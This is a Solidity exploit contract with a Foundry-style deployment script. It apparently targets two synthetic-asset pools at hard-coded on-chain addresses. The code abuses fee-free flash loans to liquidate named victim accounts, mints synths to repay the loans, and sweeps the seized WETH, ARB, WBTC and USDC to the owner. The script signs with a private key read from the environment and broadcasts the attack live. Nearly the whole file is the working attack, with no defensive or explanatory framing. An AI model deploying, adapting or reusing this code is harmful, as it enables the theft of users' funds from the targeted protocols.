// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envUint(string calldata name) external returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH is IERC20 { function deposit() external payable; function withdraw(uint256) external; }

interface IERC20X is IERC20 {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
    function flashFee(address token, uint256 amount) external view returns (uint256);
    function flashLoanFee() external view returns (uint256);
    function maxFlashLoan(address token) external view returns (uint256);
}

interface IPool {
    function deposit(address collateral, uint256 amount, address account) external;
    function withdraw(address collateral, uint256 amount, bool unwrap) external;
    function liquidate(address synthIn, address account, uint256 amount, address outAsset) external;
    function mint(address synthIn, uint256 amountIn, address to) external returns (uint256);
    function accountCollateralBalance(address account, address collateral) external view returns (uint256);
}

contract ZKSynthAttacker {
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant ARB  = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant USDC = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant POOL_C = 0x8d6E834277E4f513BacF83B0A87524c913eF8691;
    address constant POOL_F = 0x0546458d110Dff9D394C0F4621423Bc8f009A779;
    address constant CUSD = 0x1F865DEAa119f67d480c1019DA71eD06Fab18cE4;
    address constant FUSD = 0x8A9e7607635144e89Ca9424ff5B73390843217ab;

    address public immutable owner;
    event Result(uint256 wethBal, uint256 arbBal, uint256 wbtcBal, uint256 usdcBal);

    struct LiqJob { address pool; address victim; address outAsset; uint256 amountIn; }

    constructor() { owner = msg.sender; }
    receive() external payable {}

    function approveAll(address pool) internal {
        IERC20(WETH).approve(pool, type(uint256).max);
        IERC20(ARB).approve(pool, type(uint256).max);
        IERC20(WBTC).approve(pool, type(uint256).max);
        IERC20(USDC).approve(pool, type(uint256).max);
    }

    function attackC(uint256 flashAmount) public {
        require(msg.sender == owner, "owner");
        LiqJob[] memory jobs = new LiqJob[](4);
        jobs[0] = LiqJob(POOL_C, 0x10343A4bda3F4C1a064537eb020196105aeaEe5d, WETH, 1e20);
        jobs[1] = LiqJob(POOL_C, 0x10343A4bda3F4C1a064537eb020196105aeaEe5d, ARB, 1e20);
        jobs[2] = LiqJob(POOL_C, 0x10343A4bda3F4C1a064537eb020196105aeaEe5d, USDC, 1e20);
        jobs[3] = LiqJob(POOL_C, 0x54015c2F05417Af5f1F75AC75cE5a8B62eC7E972, WBTC, 1e20);
        bytes memory data = abi.encode(POOL_C, CUSD, jobs);
        IERC20X(CUSD).flashLoan(address(this), CUSD, flashAmount, data);
    }

    function attackF(uint256 flashAmount) public {
        require(msg.sender == owner, "owner");
        LiqJob[] memory jobs = new LiqJob[](2);
        jobs[0] = LiqJob(POOL_F, 0x92Ff028954F615c00aC555f2E852D0E1b85Eb5b3, WETH, 1e20);
        jobs[1] = LiqJob(POOL_F, 0x90f8477c2C34818a98C973B59CDEbFd8B50e0Dc3, USDC, 1e20);
        bytes memory data = abi.encode(POOL_F, FUSD, jobs);
        IERC20X(FUSD).flashLoan(address(this), FUSD, flashAmount, data);
    }

    function onFlashLoan(address, address token, uint256 amount, uint256 fee, bytes calldata data) external returns (bytes32) {
        require(msg.sender == token, "bad lender");
        require(fee == 0, "fee not zero");
        (address pool, address synth, LiqJob[] memory jobs) = abi.decode(data, (address, address, LiqJob[]));
        for (uint256 i = 0; i < jobs.length; i++) {
            IPool(jobs[i].pool).liquidate(synth, jobs[i].victim, jobs[i].amountIn, jobs[i].outAsset);
        }
        uint256 current = IERC20(token).balanceOf(address(this));
        uint256 shortfall = amount - current;
        uint256 mintAmt = shortfall + (shortfall / 1000) + 1e12;
        IPool(pool).mint(synth, mintAmt, address(this));
        IERC20(token).approve(token, type(uint256).max);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function withdrawPool(address pool, address[] memory assets, uint256 dustWeth) internal {
        require(msg.sender == owner, "owner");
        for (uint256 i = 0; i < assets.length; i++) {
            uint256 bal = IPool(pool).accountCollateralBalance(address(this), assets[i]);
            if (assets[i] == WETH) {
                if (bal > dustWeth) IPool(pool).withdraw(WETH, bal - dustWeth, false);
            } else if (bal > 0) {
                IPool(pool).withdraw(assets[i], bal, false);
            }
        }
    }

    function sweep(address[] memory tokens) internal {
        require(msg.sender == owner, "owner");
        for (uint256 i = 0; i < tokens.length; i++) {
            uint256 b = IERC20(tokens[i]).balanceOf(address(this));
            if (b > 0) require(IERC20(tokens[i]).transfer(owner, b), "token transfer");
        }
        if (address(this).balance > 0) {
            (bool ok,) = payable(owner).call{value: address(this).balance}("");
            require(ok, "eth transfer");
        }
    }

    function execute() external payable {
        require(msg.sender == owner, "owner");
        require(msg.value >= 0.004 ether, "seed 0.004 WETH");
        IWETH(WETH).deposit{value: 0.004 ether}();
        approveAll(POOL_C); approveAll(POOL_F);
        IPool(POOL_C).deposit(WETH, 0.002 ether, address(this));
        IPool(POOL_F).deposit(WETH, 0.002 ether, address(this));
        // CUSD.maxFlashLoan == max uint - supply; fee == 0
        require(IERC20X(CUSD).flashLoanFee() == 0 && IERC20X(FUSD).flashLoanFee() == 0, "flash fee");
        attackC(1e31);
        attackF(1e31);
        address[] memory assetsC = new address[](4);
        assetsC[0] = ARB; assetsC[1] = USDC; assetsC[2] = WBTC; assetsC[3] = WETH;
        withdrawPool(POOL_C, assetsC, 1e7);
        address[] memory assetsF = new address[](2);
        assetsF[0] = USDC; assetsF[1] = WETH;
        withdrawPool(POOL_F, assetsF, 1e7);
        address[] memory tokens = new address[](4);
        tokens[0] = WETH; tokens[1] = ARB; tokens[2] = WBTC; tokens[3] = USDC;
        sweep(tokens);
        emit Result(IERC20(WETH).balanceOf(owner), IERC20(ARB).balanceOf(owner), IERC20(WBTC).balanceOf(owner), IERC20(USDC).balanceOf(owner));
    }
}

contract ZKSynthScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        uint256 seed = vm.envOr("SEED_WEI", uint256(0.004 ether));
        vm.startBroadcast(pk);
        ZKSynthAttacker a = new ZKSynthAttacker();
        a.execute{value: seed}();
        vm.stopBroadcast();
        emit log_named_address("attacker_contract", address(a));
        emit log_named_uint("expected_net_gross_usdc_approx_2_00", 2);
    }
}
